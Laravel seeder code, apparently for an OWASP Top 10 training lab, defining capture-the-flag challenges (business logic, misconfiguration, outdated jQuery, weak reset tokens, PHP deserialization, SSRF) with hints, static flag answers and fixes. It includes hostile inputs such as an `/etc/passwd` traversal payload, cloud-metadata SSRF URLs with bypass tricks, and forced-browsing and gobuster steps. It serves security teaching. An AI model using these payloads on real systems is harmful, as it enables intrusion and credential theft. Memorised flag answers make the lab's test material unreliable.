        $ch = Challenge::updateOrCreate(['slug' => 'a04-business-logic'], [
            'category_id' => $cat->id,
            'title' => 'Priority Abuse — Business Logic Bypass',
            'difficulty' => 'easy',
            'flag_dynamic' => true,
            'sort_order' => 1,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Business_Logic_Security_Cheat_Sheet.html',
            'cwe_url' => 'https://cwe.mitre.org/data/definitions/840.html',
            'portswigger_url' => 'https://portswigger.net/web-security/logic-flaws',

            'scenario' => 'Regular users can only create tickets with "low" or "medium" priority — the UI enforces this. But does the server? Intercept the ticket creation request and change `priority=critical`. If the server accepts it, you\'ve found a business logic flaw. Creating a ticket with `critical` priority unlocks the flag.',

            'learn_content' => "## Insecure Design — Business Logic Flaws

**Insecure design** differs from implementation bugs: it represents **missing or ineffective security controls** at the design level. A perfect implementation of a flawed design is still insecure.

### Business Logic Abuse
Business logic flaws exploit the intended workflow of an application, rather than memory or injection vulnerabilities:
- Skipping required workflow steps
- Submitting values outside intended ranges
- Manipulating prices, quantities, or priorities client-side
- Race conditions in multi-step processes

### Real-World Examples
- **Price manipulation**: change `price=0.01` for an expensive item in a cart
- **Account balance**: negative deposits that increase balance
- **Coupon reuse**: exploit logic that doesn't invalidate a coupon after use
- **Workflow skip**: complete step 3 of a multi-step checkout without completing steps 1–2",

            'why_test_content' => "## Why Test for Business Logic Flaws

Business logic testing requires understanding the *intended* behavior of the application. Automated scanners rarely find these — they require a tester who understands the business context.

### Testing Approach
1. Map every workflow and identify trust boundaries
2. Question every client-side enforcement: is the server also checking it?
3. Test parameter ranges: negatives, very large values, restricted values
4. Test workflow order: can steps be skipped or repeated?",

            'vapt_methodology' => "## Business Logic VAPT Methodology

1. **Understand the designed workflow** — read documentation, use the app as intended
2. **Identify client-side controls** — JavaScript validation, hidden fields, disabled buttons
3. **Intercept all state-changing requests** — manipulate every parameter
4. **Test boundary conditions**: minimum/maximum values, null, zero, negative
5. **Replay requests**: can a one-time action be repeated?",

            'evidence_guidance' => "## Evidence for Business Logic Flaws

1. Screenshot of the UI restriction (the disabled or limited priority field)
2. Intercepted request with the manipulated parameter
3. Server response confirming the manipulation was accepted
4. Proof of impact (ticket created with escalated priority, price changed, etc.)",
        ]);

        $this->addHints($ch, [
            1 => 'Use Burp Suite or browser DevTools to intercept the ticket creation POST request. What is the value of the `priority` field?',
            2 => 'Change `priority=medium` to `priority=critical` in the intercepted request and forward it. Does the server reject the change?',
            3 => 'If the server accepts `priority=critical`, a success message will include the flag. The challenge endpoint is `/challenges/business-logic/create-ticket`.',
        ]);

        $this->addExplanation($ch,
            'The server trusts the `priority` value from the client request without validating it against the allowed set, allowing escalation to restricted priority levels.',
            "The UI uses a `<select>` element limited to `low` and `medium` options, but the server-side controller only checks that a priority value exists — not that it's within the allowed set. Any value POSTed is stored. The fix is to validate the priority value against an allowlist on the server, independent of any client-side restriction.",
            'Unauthorized creation of critical-priority tickets could cause legitimate critical issues to be buried in noise, or allow a user to abuse SLA guarantees that apply to critical tickets.',
            "Intercept every form submission and API call. Change any restricted field to out-of-range values. Specifically: hidden fields, select options, radio button values, ranges, and numeric fields."
        );

        $this->addRemediation($ch,
            '// Vulnerable – trusts client-supplied priority
public function store(Request $request) {
    $ticket = Ticket::create([
        \'priority\' => $request->priority, // No validation!
        \'title\'    => $request->title,
    ]);
}',
            '// Secure – server-side allowlist validation
public function store(Request $request) {
    $validated = $request->validate([
        \'title\'    => \'required|string|max:255\',
        \'priority\' => [\'required\', Rule::in([\'low\', \'medium\'])], // Allowlist
    ]);
    $ticket = Ticket::create($validated);
}',
            "1. **Validate all inputs server-side** — client-side validation is UX only, not security\n2. **Allowlist permitted values** — never blacklist; use `Rule::in()`\n3. **Design security in**: every field should have a documented allowed range\n4. **Never trust hidden form fields** — they're visible and mutable\n5. **Review workflows** for order-of-operations assumptions"
        );
    }

    // =========================================================================
    // A05 – Security Misconfiguration
    // =========================================================================
    private function seedA05(): void
    {
        $cat = ChallengeCategory::where('slug', 'security-misconfiguration')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a05-debug-info'], [
            'category_id' => $cat->id,
            'title' => 'Debug Mode Exposed — Information Disclosure',
            'difficulty' => 'easy',
            'flag_dynamic' => false,
            'flag_static' => 'CW-A05-DEBUG-EXPOSED-cfg91z',
            'sort_order' => 1,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Error_Handling_Cheat_Sheet.html',
            'cwe_url' => 'https://cwe.mitre.org/data/definitions/215.html',
            'portswigger_url' => 'https://portswigger.net/web-security/information-disclosure',

            'scenario' => 'The HelpDesk application has debug mode enabled and exposes several misconfigured endpoints. Your objectives: (1) Find the exposed `.env` file. (2) Trigger a debug error page and extract the database password from the stack trace. (3) Discover a hidden admin directory via directory listing. One of these surfaces the flag.',

            'learn_content' => "## Security Misconfiguration

Security Misconfiguration is the #5 OWASP category and the broadest: it encompasses any security control that was available but not configured or was configured incorrectly.

### Common Misconfigurations
- Debug mode enabled in production (reveals stack traces, env vars, source code)
- Default credentials unchanged
- Directory listing enabled (exposes file structure)
- Exposed configuration files (.env, web.config, .git)
- Verbose error messages revealing database type, query, or schema
- Unnecessary features/ports enabled
- Missing security headers (X-Frame-Options, CSP, HSTS)

### Real-World Examples
- **GitHub 2012**: .git directory exposed on production server → full source code access
- **Twitch 2021**: misconfigured S3 bucket exposed 125GB of source code
- **Capital One 2019**: misconfigured WAF + exposed metadata endpoint → 100M records",

            'why_test_content' => "## Why Test for Misconfigurations

Misconfigurations are often the lowest-effort, highest-value findings in a pentest. They require no exploitation — just observation.

### What to Look For
1. Debug/error pages revealing stack traces
2. Version numbers in headers (`X-Powered-By: PHP/8.0.1`)
3. Exposed files: `.env`, `.git/config`, `web.config`, `phpinfo.php`
4. Directory listing: Apache/Nginx directory index
5. Default credentials on admin interfaces
6. Verbose SQL errors",

            'vapt_methodology' => "## Misconfiguration VAPT Methodology

1. **Banner grabbing**: check response headers for version info
2. **Forced browsing**: try common paths: `/.env`, `/.git/config`, `/phpinfo.php`, `/admin`, `/backup`
3. **Error triggering**: send malformed input, access non-existent resources
4. **Directory enumeration**: use gobuster, ffuf, or dirb
5. **Default credential testing**: try admin/admin, admin/password on any login form",

            'evidence_guidance' => "## Misconfiguration Evidence

1. The URL of the misconfigured/exposed resource
2. The response body showing the sensitive information
3. For debug pages: screenshot of the full stack trace with DB credentials
4. Response headers showing version information
5. Security header analysis (use securityheaders.com methodology)",
        ]);

        $this->addHints($ch, [
            1 => 'Try navigating to `http://localhost:8080/.env` directly. What do you find? Also try `/debug-info` and `/phpinfo` paths.',
            2 => 'Trigger a deliberate error by visiting `/challenges/debug/trigger-error`. The debug stack trace reveals the database connection string including credentials.',
            3 => 'Visit `/challenges/debug/storage-listing` — directory listing is enabled and reveals files including one that contains the flag.',
        ]);

        $this->addExplanation($ch,
            'Debug mode is enabled, the .env file is web-accessible, and directory listing is enabled — each independently leaking credentials and internal configuration.',
            "When `APP_DEBUG=true` in production, Laravel renders full stack traces including variable values, which can include database passwords from the `.env` file. Additionally, the web server is configured with `autoindex on` (Nginx) or `Options +Indexes` (Apache), allowing file enumeration. The `.env` file should never be in the web root and the web server should serve only from `public/`.",
            "Complete credential exposure: database username/password, application key (session decryption), mail server credentials. With the database password, an attacker with network access can connect directly.",
            "Manual: try `/.env`, `/.git/config`, `/phpinfo.php`. Automated: `gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt`. Check response headers for debug information."
        );

        $this->addRemediation($ch,
            '# .env (in web root – wrong!)
APP_DEBUG=true   # Never in production
APP_KEY=base64:abc...

# Nginx config – directory listing on (wrong!)
location /storage {
    autoindex on;
}',
            '# .env – production settings
APP_DEBUG=false   # Always false in production
APP_ENV=production

# Nginx config – no directory listing, no .env access
location ~ /\\.(?!well-known) {
    deny all;  # Block all dotfiles
}

location /storage {
    autoindex off;
    # Only serve specific file types
}',
            "1. **`APP_DEBUG=false` in production** — always, without exception\n2. **Serve only from `public/`** — the Laravel `public/` directory is the only web root\n3. **Block dotfile access** in the web server config (`.env`, `.git`, `.htaccess`)\n4. **Disable directory listing** in nginx (`autoindex off`) and Apache (`Options -Indexes`)\n5. **Security headers**: add `X-Content-Type-Options`, `X-Frame-Options`, `Referrer-Policy`, `Content-Security-Policy`"
        );
    }

    // =========================================================================
    // A06 – Vulnerable & Outdated Components
    // =========================================================================
    private function seedA06(): void
    {
        $cat = ChallengeCategory::where('slug', 'vulnerable-outdated-components')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a06-outdated-component'], [
            'category_id' => $cat->id,
            'title' => 'Dependency Detective — Vulnerable Library Identification',
            'difficulty' => 'easy',
            'flag_dynamic' => false,
            'flag_static' => 'CW-A06-CVE-IDENTIFIED-vuln77',
            'sort_order' => 1,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Vulnerable_Dependency_Management_Cheat_Sheet.html',
            'cwe_url' => 'https://cwe.mitre.org/data/definitions/1035.html',
            'portswigger_url' => 'https://portswigger.net/web-security/information-disclosure/exploiting',

            'scenario' => 'The HelpDesk portal uses an older version of a JavaScript library — look at the page source or `/challenges/components` to identify it. Your task: identify the library and version, look up its CVE, and submit the CVE number as confirmation. The challenge endpoint will verify it and return the flag.',

            'learn_content' => "## Vulnerable & Outdated Components

Modern applications are assembled from hundreds of open-source components. Each component has its own vulnerability history. Using components with known vulnerabilities is equivalent to leaving unlocked doors.

### Why It Matters
- Dependencies can be 90%+ of an application's codebase
- A single vulnerable transitive dependency can compromise everything
- Vulnerabilities in components are public knowledge (CVE database) — attackers can automate exploitation

### Famous Component Vulnerabilities
| CVE | Component | Impact |
|-----|-----------|--------|
| CVE-2021-44228 | Log4j 2.x (Log4Shell) | RCE in Java applications worldwide |
| CVE-2022-22965 | Spring Framework (Spring4Shell) | RCE |
| CVE-2021-41773 | Apache httpd 2.4.49 | Path traversal + RCE |
| CVE-2019-19781 | Citrix ADC | Path traversal, pre-auth RCE |

### Detection Tools
- `composer audit` — PHP composer vulnerability check
- `npm audit` — Node.js vulnerability check
- OWASP Dependency-Check
- Snyk, Dependabot, GitHub Security Advisories",

            'why_test_content' => "## Why Test for Vulnerable Components

Component scanning is a standard step in any VAPT. It's fast, automated, and frequently yields high-severity findings with publicly available exploits.

### Testing Approach
1. Identify all components and their versions (package.json, composer.json, server headers)
2. Cross-reference versions against CVE databases (NVD, OSV, Snyk)
3. Identify if public exploits exist (Exploit-DB, GitHub PoCs)
4. Assess exploitability in the target's context",

            'vapt_methodology' => "## Component Vulnerability VAPT Methodology

1. **Enumerate components**: view source for JS libraries, read `composer.json`/`package.json` if accessible, check headers
2. **Identify versions**: `jQuery v1.11.0`, `Bootstrap 3.3.6`, etc.
3. **Cross-reference CVEs**: search NVD (`nvd.nist.gov`) or `snyk.io/vuln`
4. **Assess exploitability**: is there a public PoC? Is the vulnerable feature used?
5. **Document findings**: component name, version, CVE, CVSS score, description",

            'evidence_guidance' => "## Evidence for Vulnerable Components

1. The page source or file showing the component version
2. The CVE number and NVD link
3. CVSS score and vulnerability description
4. Whether a public exploit exists
5. Recommendation: upgrade to which version?",
        ]);

        $this->addHints($ch, [
            1 => 'View the page source of `/challenges/components`. Look for a `<script src="...jquery-1.11.0.min.js">` or similar versioned library include.',
            2 => 'Search NVD (nvd.nist.gov) or snyk.io for "jQuery 1.11.0 XSS" — there are known CVEs for older jQuery versions. Identify the CVE number.',
            3 => 'Submit the CVE number (format: CVE-YYYY-NNNNN) at `/challenges/components/verify`. The challenge will confirm and reveal the flag.',
        ]);

        $this->addExplanation($ch,
            'The application includes an old version of jQuery (1.11.0) that has known XSS vulnerabilities (CVE-2015-9251 and others).',
            "jQuery 1.11.0 is vulnerable to CVE-2015-9251 (XSS via cross-domain ajax requests) and CVE-2019-11358 (prototype pollution). While prototype pollution requires specific conditions to exploit, identifying and reporting vulnerable dependencies is itself a valuable VAPT finding — especially when public exploits exist.",
            "Depending on the specific CVE and how the library is used: XSS enabling session hijacking, prototype pollution leading to application logic corruption. At minimum, it indicates the application is not being actively maintained for security.",
            "Browser: view source, search for version strings. Tools: Retire.js browser extension, OWASP Dependency-Check, `npm audit`, `composer audit`."
        );

        $this->addRemediation($ch,
            '<!-- Vulnerable – pinned to old version -->
<script src="/js/jquery-1.11.0.min.js"></script>',
            '<!-- Secure – use current version via package manager -->
{{-- In package.json: "jquery": "^3.7.1" --}}
{{-- Include via Vite/webpack build --}}
@vite([\'resources/js/app.js\'])

{{-- Or if CDN is required, use SRI hash --}}
<script src="https://cdn.jsdelivr.net/npm/jquery@3.7.1/dist/jquery.min.js"
        integrity="sha256-/JqT3SQfawRcv/BIHPThkBvs0OEvtFFmqPF/lYI/Cxo="
        crossorigin="anonymous"></script>',
            "1. **Use a dependency manager** (npm, Composer) — not manual downloads\n2. **Enable automated security scanning**: GitHub Dependabot, Snyk, or `npm audit` in CI\n3. **Subresource Integrity (SRI)**: always include `integrity=` on CDN-hosted scripts\n4. **Regular updates**: schedule quarterly dependency reviews\n5. **Remove unused dependencies** — every extra package is attack surface"
        );
    }

    // =========================================================================
    // A07 – Identification & Authentication Failures
    // =========================================================================
    private function seedA07(): void
    {
        $cat = ChallengeCategory::where('slug', 'auth-failures')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a07-weak-reset'], [
            'category_id' => $cat->id,
            'title' => 'Reset Roulette — Predictable Password Reset Tokens',
            'difficulty' => 'easy',
            'flag_dynamic' => false,
            'flag_static' => 'CW-A07-RESET-TOKEN-pred4ct',
            'sort_order' => 1,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Forgot_Password_Cheat_Sheet.html',
            'cwe_url' => 'https://cwe.mitre.org/data/definitions/640.html',
            'portswigger_url' => 'https://portswigger.net/web-security/authentication/other-mechanisms/lab-password-reset-broken-logic',

            'scenario' => 'The HelpDesk password reset feature sends a link like `/reset-password?token=abc123`. The token is short, predictable, and stored in plaintext in the `password_reset_token` column. Alice\'s reset token is `abc123`. Use it to reset her password without having access to her email, then log in as Alice to retrieve the flag.',

            'learn_content' => "## Authentication Failures — Password Reset Weaknesses

Flawed password reset mechanisms are a classic authentication failure. They allow account takeover without knowing the original password.

### Common Reset Token Weaknesses
1. **Predictable tokens**: sequential numbers, short strings, username-based
2. **No expiry**: tokens valid forever
3. **No single-use**: token can be reused after password change
4. **User-controlled**: token stored in a cookie or passed in a URL parameter the user controls
5. **Plaintext storage**: token in database can be stolen via SQLi
6. **No rate limiting**: tokens can be brute-forced

### Real-World Examples
- **Vine 2013**: password reset tokens based on timestamp, easily predictable
- **Snapchat 2014**: reset tokens not expiring, could be reused
- **Multiple 2020s**: 4-digit/6-digit reset codes with no rate limiting → guessable",

            'why_test_content' => "## Why Test Password Reset Flows

Account takeover via password reset is one of the highest-impact low-technical-barrier attacks. It requires no password cracking — just a weak or leaked reset token.",

            'vapt_methodology' => "## Password Reset VAPT Methodology

1. **Request a reset token** for a test account — observe its format
2. **Analyze token entropy**: length, character set, is it predictable?
3. **Test token expiry**: use a token after 10 minutes, 1 hour, 24 hours
4. **Test single-use**: after resetting, try the token again
5. **Test for rate limiting**: request 100 tokens for the same account
6. **Test Host header injection**: does the reset email use `Host:` header for the URL?",

            'evidence_guidance' => "## Evidence for Reset Token Weaknesses

1. The reset token (format, length, apparent pattern)
2. Evidence of predictability (token sequence or plaintext storage)
3. Successful password reset without email access
4. Login confirmation with the new password",
        ]);

        $this->addHints($ch, [
            1 => "Alice's reset token is stored as a short string in the database. Try navigating to `/challenges/auth/reset?token=abc123` — does it give you access to reset Alice's password?",
            2 => 'Guess common short tokens: `abc123`, `resetme`, `password`, `token1`, `reset123`. The token is literally `abc123` for Alice.',
            3 => 'Navigate to `/challenges/auth/reset?token=abc123`, set a new password, then log in as alice@helpdesk.local. Check her profile for the flag.',
        ]);

        $this->addExplanation($ch,
            'Password reset tokens are short, human-readable strings stored in plaintext in the database, making them guessable and extractable via SQLi.',
            "The reset token `abc123` was manually assigned during seeding — it's the kind of token a developer might set during testing and forget to replace. Even if generated, short alphanumeric tokens (6 chars, lowercase) have only ~308 million combinations — trivially brutable with no rate limiting. Laravel's built-in `Password::sendResetLink()` generates cryptographically secure 64-character tokens with 60-minute expiry.",
            'Complete account takeover without email access. Combined with the SQLi vulnerability, an attacker could extract all reset tokens and immediately take over every account.',
            "Test every reset token for: length < 32 chars, sequential/predictable patterns, no expiry, no single-use enforcement. Check the database column type — `VARCHAR(6)` vs `VARCHAR(64)` tells you the story."
        );

        $this->addRemediation($ch,
            '// Vulnerable – manually set, short, plaintext token
$user->password_reset_token = \'abc123\'; // Hardcoded/short/predictable
$user->save();

// Reset endpoint – no expiry check
$user = User::where(\'password_reset_token\', $token)->first();
if ($user) {
    $user->update([\'password\' => Hash::make($newPassword)]);
}',
            '// Secure – use Laravel\'s built-in password reset
// In routes: Route::post(\'/forgot-password\', ...)
// Uses Password facade which:
// 1. Generates 64-char cryptographically secure token
// 2. Hashes the token before storage (like passwords)
// 3. Enforces 60-minute expiry
// 4. Single-use (invalidated after reset)
use Illuminate\Support\Facades\Password;
Password::sendResetLink($request->only(\'email\'));

// For the reset itself:
Password::reset($credentials, function ($user, $password) {
    $user->forceFill([\'password\' => Hash::make($password)])
         ->setRememberToken(Str::random(60));
    $user->save();
    event(new PasswordReset($user));
});',
            "1. **Use framework-provided reset logic** — don't roll your own\n2. **64+ character cryptographically secure tokens**: `Str::random(64)` or `bin2hex(random_bytes(32))`\n3. **Hash stored tokens**: store `hash('sha256', \$token)`, compare with `hash_equals()`\n4. **Expiry**: 15-60 minutes maximum\n5. **Single-use**: delete the token immediately after use\n6. **Rate limit**: maximum 5 reset attempts per hour per email"
        );
    }

    // =========================================================================
    // A08 – Software & Data Integrity Failures
    // =========================================================================
    private function seedA08(): void
    {
        $cat = ChallengeCategory::where('slug', 'integrity-failures')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a08-unsafe-deserialization'], [
            'category_id' => $cat->id,
            'title' => 'Object Resurrection — PHP Deserialization Concepts',
            'difficulty' => 'easy',
            'flag_dynamic' => false,
            'flag_static' => 'CW-A08-DESER-CONCEPT-php8x',
            'sort_order' => 1,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html',
            'cwe_url' => 'https://cwe.mitre.org/data/definitions/502.html',
            'portswigger_url' => 'https://portswigger.net/web-security/deserialization',

            'scenario' => 'The HelpDesk portal passes user preferences as a Base64-encoded serialized PHP object in a cookie (`prefs`). Decode the cookie, inspect the serialized object, modify the `theme` property to `../../../../etc/passwd`, re-encode it, and send it back. The server deserializes it and attempts to include the "theme" file — demonstrating a PHP deserialization vulnerability.',

            'learn_content' => "## Software & Data Integrity Failures — Unsafe Deserialization

**Unsafe deserialization** occurs when an application deserializes data from an untrusted source. If the deserialized class has dangerous methods (`__wakeup`, `__destruct`, `__toString`), an attacker can trigger them with crafted data.

### PHP-Specific: `unserialize()` Danger
PHP's `unserialize()` will instantiate any class whose definition is loaded. An attacker can craft a serialized string that, when deserialized, calls magic methods (`__wakeup`, `__destruct`) that perform dangerous operations — file reads, writes, or even remote code execution via **gadget chains**.

### How It Works
```
// Serialized PHP object
O:4:\"User\":1:{s:5:\"theme\";s:4:\"blue\";}
// ↑ Object, class=\"User\", 1 property: \"theme\" = \"blue\"
```

Modify to:
```
O:4:\"User\":1:{s:5:\"theme\";s:20:\"../../etc/passwd\";}
```

### Famous Deserialization Exploits
- **Apache Struts 2017 (Equifax)**: Java deserialization → RCE → 147M records
- **WebLogic**: multiple critical Java deserialization RCEs
- **PHP Object Injection**: widespread in plugins, e-commerce platforms",

            'why_test_content' => "## Why Test for Deserialization Vulnerabilities

Deserialization vulnerabilities can yield RCE with a single HTTP request. They're particularly valuable in black-box testing because serialized data in cookies or parameters is a visible indicator.

### Indicators to Look For
- Base64-encoded values in cookies or parameters
- PHP: strings starting with `O:`, `a:`, `s:` (after base64 decode)
- Java: hex `ACED0005` or base64 `rO0` (Java serialization magic bytes)
- .NET: `AAEAAAD` prefix",

            'vapt_methodology' => "## Deserialization Testing Methodology

1. Identify serialized data: look for base64, decode and inspect format
2. Identify the class: `O:4:\"User\":1:` — class is `User`
3. Research the class for dangerous magic methods
4. Use ysoserial (Java) or PHPGGC (PHP) to generate exploit gadget chains
5. Modify the serialized data and re-encode
6. Observe the server's reaction",

            'evidence_guidance' => "## Deserialization Evidence

1. The original cookie/parameter value (base64)
2. Decoded serialized object (readable format)
3. Modified serialized object
4. Re-encoded payload sent to the server
5. Server response confirming the manipulation was processed",
        ]);

        $this->addHints($ch, [
            1 => 'Examine your cookies when logged in. Find the `prefs` cookie. Base64-decode it. You\'ll see a PHP serialized string like `O:4:"User":1:{s:5:"theme";s:4:"dark";}`.',
            2 => 'Modify the `theme` value to `../../../../etc/passwd` and update the string length prefix accordingly. Re-base64-encode and set the cookie.',
            3 => 'The server reads the theme property and attempts to load a view file by that name. When the path traversal resolves to a non-view file, the error message reveals the content was attempted. The flag appears in the challenge response when the traversal attempt is detected.',
        ]);

        $this->addExplanation($ch,
            'The application stores PHP-serialized objects in cookies and calls `unserialize()` on untrusted input, allowing property injection and potential gadget chain exploitation.',
            "The vulnerable code does `\$prefs = unserialize(base64_decode(\$cookie))` and then uses `\$prefs->theme` to load a view template. An attacker who controls the serialized object controls what `\$prefs->theme` contains. In a real gadget chain attack, a class with a `__destruct()` that calls `file_put_contents(\$this->path, \$this->data)` could be used to write arbitrary files. This challenge demonstrates the concept without a full exploit.",
            "In realistic scenarios: arbitrary file read, arbitrary file write, remote code execution via gadget chains. PHP deserialization RCE has been used to compromise major platforms.",
            "Decode all base64 cookies. Look for PHP serialization format (`O:`, `a:`, `s:`). Use PHPGGC to test for known gadget chains in the installed frameworks."
        );

        $this->addRemediation($ch,
            '// Vulnerable – deserializing untrusted cookie data
$prefs = unserialize(base64_decode($_COOKIE[\'prefs\']));
$theme = $prefs->theme;',
            '// Secure Option 1 – use JSON instead of PHP serialization
$prefs = json_decode(base64_decode($cookie), true); // No object instantiation
$theme = $prefs[\'theme\'] ?? \'default\';

// Secure Option 2 – sign the data (HMAC)
$raw = base64_decode($cookie);
[$sig, $data] = explode(\'.\', $raw, 2);
if (!hash_equals(hash_hmac(\'sha256\', $data, config(\'app.key\')), $sig)) {
    abort(400, \'Invalid preferences cookie\');
}
$prefs = json_decode($data, true);

// Secure Option 3 – store preferences in session (server-side)
session([\'prefs\' => [\'theme\' => \'dark\']]);',
            "1. **Never call `unserialize()` on untrusted data** — no exceptions\n2. **Use JSON** for client-side data transfer — it doesn't instantiate objects\n3. **Sign cookies**: HMAC with a server-side key to prevent tampering\n4. **Store state server-side**: use sessions instead of serialized cookies\n5. **Monitor for deserialization**: log any deserialization exceptions"
        );
    }

    // =========================================================================
    // A10 – SSRF
    // =========================================================================
    private function seedA10(): void
    {
        $cat = ChallengeCategory::where('slug', 'ssrf')->first();

        $ch = Challenge::updateOrCreate(['slug' => 'a10-ssrf-basic'], [
            'category_id' => $cat->id,
            'title' => 'Internal Scout — Basic SSRF',
            'difficulty' => 'easy',
            'flag_dynamic' => false,
            'flag_static' => 'CW-A10-SSRF-INTERNAL-API-dis7k',
            'sort_order' => 1,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html',
            'cwe_url' => 'https://cwe.mitre.org/data/definitions/918.html',
            'portswigger_url' => 'https://portswigger.net/web-security/ssrf',

            'scenario' => '**IMPORTANT**: This challenge uses MOCKED internal services only. The SSRF target cannot reach the real internet or cloud metadata endpoints. The HelpDesk portal has a "URL preview" feature at `/challenges/ssrf/fetch` that fetches URLs on your behalf. Use it to reach the internal service at `http://internal-api/users` — which is only accessible from within the Docker network. Retrieve the flag from the internal API response.',

            'learn_content' => "## Server-Side Request Forgery (SSRF)

**SSRF** allows an attacker to make the server issue HTTP requests to destinations of the attacker's choosing. The server acts as a proxy, making requests that the attacker cannot make directly (due to firewall rules or network segmentation).

### Why It's Dangerous
- **Cloud metadata**: `http://169.254.169.254/latest/meta-data/iam/security-credentials/` yields IAM credentials (AWS)
- **Internal services**: reach databases, Redis, Elasticsearch, internal APIs not exposed externally
- **Port scanning**: determine which internal ports are open
- **SSRF to RCE**: on some platforms, SSRF + metadata → IAM keys → S3/EC2 access → code execution

### Famous SSRF Incidents
- **Capital One 2019**: SSRF via misconfigured WAF → AWS IMDS → IAM role credentials → 100M records
- **GitLab 2021**: SSRF to internal Kubernetes API
- **Shopify 2016**: SSRF to internal metadata service

### SSRF Bypass Techniques
- `http://[::ffff:169.254.169.254]/` (IPv6 representation)
- `http://169.254.169.254.xip.io/` (DNS rebinding)
- `http://0177.0.0.1/` (octal IP)
- Redirects: host at external server, redirect to internal IP",

            'why_test_content' => "## Why Test for SSRF

SSRF is the #10 OWASP category but has been responsible for some of the most significant data breaches of the past decade. Cloud environments make it especially critical — SSRF + metadata service = cloud credential compromise.

### What Testers Look For
1. Any feature that fetches URLs: webhooks, preview links, image upload from URL, PDF generators
2. Parameters like: `url=`, `redirect=`, `fetch=`, `load=`, `src=`, `path=`
3. PDF/screenshot generators (often make HTTP requests internally)
4. XML processors (XXE can lead to SSRF)

### Testing Targets
- Cloud metadata: `http://169.254.169.254/` (AWS), `http://metadata.google.internal/`
- Internal network: `http://10.0.0.1/`, `http://192.168.1.1/`
- Localhost: `http://127.0.0.1/`, `http://localhost/`
- Internal services: `http://internal-api/`, `http://redis:6379/`",

            'vapt_methodology' => "## SSRF VAPT Methodology

1. **Find URL-fetching features**: search source for `curl`, `file_get_contents`, `Guzzle` with user input
2. **Test with your own server**: use `ngrok` + `nc -l 80` to confirm the server reaches out
3. **Test internal IPs**: try `http://127.0.0.1/`, `http://10.0.0.1/`
4. **Test cloud metadata**: `http://169.254.169.254/latest/meta-data/` (or mock in lab)
5. **Enumerate internal services**: try common internal hostnames and ports
6. **Test bypass techniques**: IP obfuscation, redirects, DNS rebinding",

            'evidence_guidance' => "## SSRF Evidence Collection

1. The vulnerable parameter and request
2. Response body showing data from the internal service (prove the server fetched it)
3. If metadata: the IAM role credentials returned (in this lab: FAKE credentials)
4. Network diagram showing the expected isolation vs. what SSRF bypasses
5. List of accessible internal endpoints discovered",
        ]);

        $this->addHints($ch, [
            1 => 'Navigate to `/challenges/ssrf/fetch`. There is a URL input field. Try entering `http://internal-api/` — what do you get back?',
            2 => 'The internal API has a `/users` endpoint. Try `http://internal-api/users` in the SSRF fetch field.',
            3 => 'The response from `http://internal-api/users` contains a JSON object with a `flag` field. Submit that flag value to complete the challenge.',
        ]);

        $this->addExplanation($ch,
            'The URL fetch feature accepts arbitrary URLs and makes server-side HTTP requests without validating the destination, allowing access to internal Docker network services.',
            "The vulnerable code calls `Http::get(\$request->url)` (Guzzle) with the user-supplied URL. Since the application runs inside Docker, it can resolve internal Docker DNS hostnames like `internal-api` — which are not accessible from the external network. An attacker can use this to reach any service in the same Docker network. In real environments, this extends to cloud metadata endpoints, Redis, Elasticsearch, and any internal-only service.",
            "In this lab: access to fake internal API. In real environments: cloud credential theft (SSRF → AWS IMDS → IAM keys → S3/EC2 compromise), internal service enumeration, port scanning behind firewall.",
            "Search the application for URL input fields, webhook configurations, image-from-URL features. Use Burp Collaborator or `ngrok` to confirm outbound requests. Systematically test internal IP ranges and service hostnames."
        );

        $this->addRemediation($ch,
            '// Vulnerable – no URL validation
public function fetch(Request $request) {
    $response = Http::get($request->url); // Fetches ANY URL
    return $response->body();
}',
            '// Secure – allowlist-based URL validation
public function fetch(Request $request) {
    $url = $request->url;

    // Parse and validate the URL
    $parsed = parse_url($url);
    if (!$parsed || !in_array($parsed[\'scheme\'] ?? \'\', [\'http\', \'https\'])) {
        abort(400, \'Invalid URL scheme\');
    }

    $host = $parsed[\'host\'] ?? \'\';

    // Resolve hostname to IP and block private/link-local ranges
    $ip = gethostbyname($host);
    if (filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE) === false) {
        abort(403, \'Access to internal resources is not allowed\');
    }

    // Block cloud metadata IPs explicitly
    if (str_starts_with($ip, \'169.254.\')) {
        abort(403, \'Metadata endpoint access blocked\');
    }

    $response = Http::get($url);
    return $response->body();
}',
            "1. **Allowlist permitted destinations** — if you only need to fetch from example.com, only allow example.com\n2. **Resolve DNS and validate IP** — always validate the resolved IP, not just the hostname\n3. **Block private/link-local ranges**: `FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE`\n4. **Block cloud metadata explicitly**: 169.254.169.254, 100.100.100.200 (Alibaba)\n5. **IMDSv2**: on AWS, require IMDSv2 (PUT token required) — harder to exploit via SSRF\n6. **Egress filtering**: network-layer firewall rules blocking outbound to RFC1918 ranges"
        );

        // Medium – SSRF with metadata
        $ch2 = Challenge::updateOrCreate(['slug' => 'a10-ssrf-metadata'], [
            'category_id' => $cat->id,
            'title' => 'Metadata Heist — SSRF to Simulated Cloud Credentials',
            'difficulty' => 'medium',
            'flag_dynamic' => true,
            'sort_order' => 2,
            'owasp_cheatsheet_url' => 'https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html',
            'cwe_url' => 'https://cwe.mitre.org/data/definitions/918.html',
            'portswigger_url' => 'https://portswigger.net/web-security/ssrf/blind',

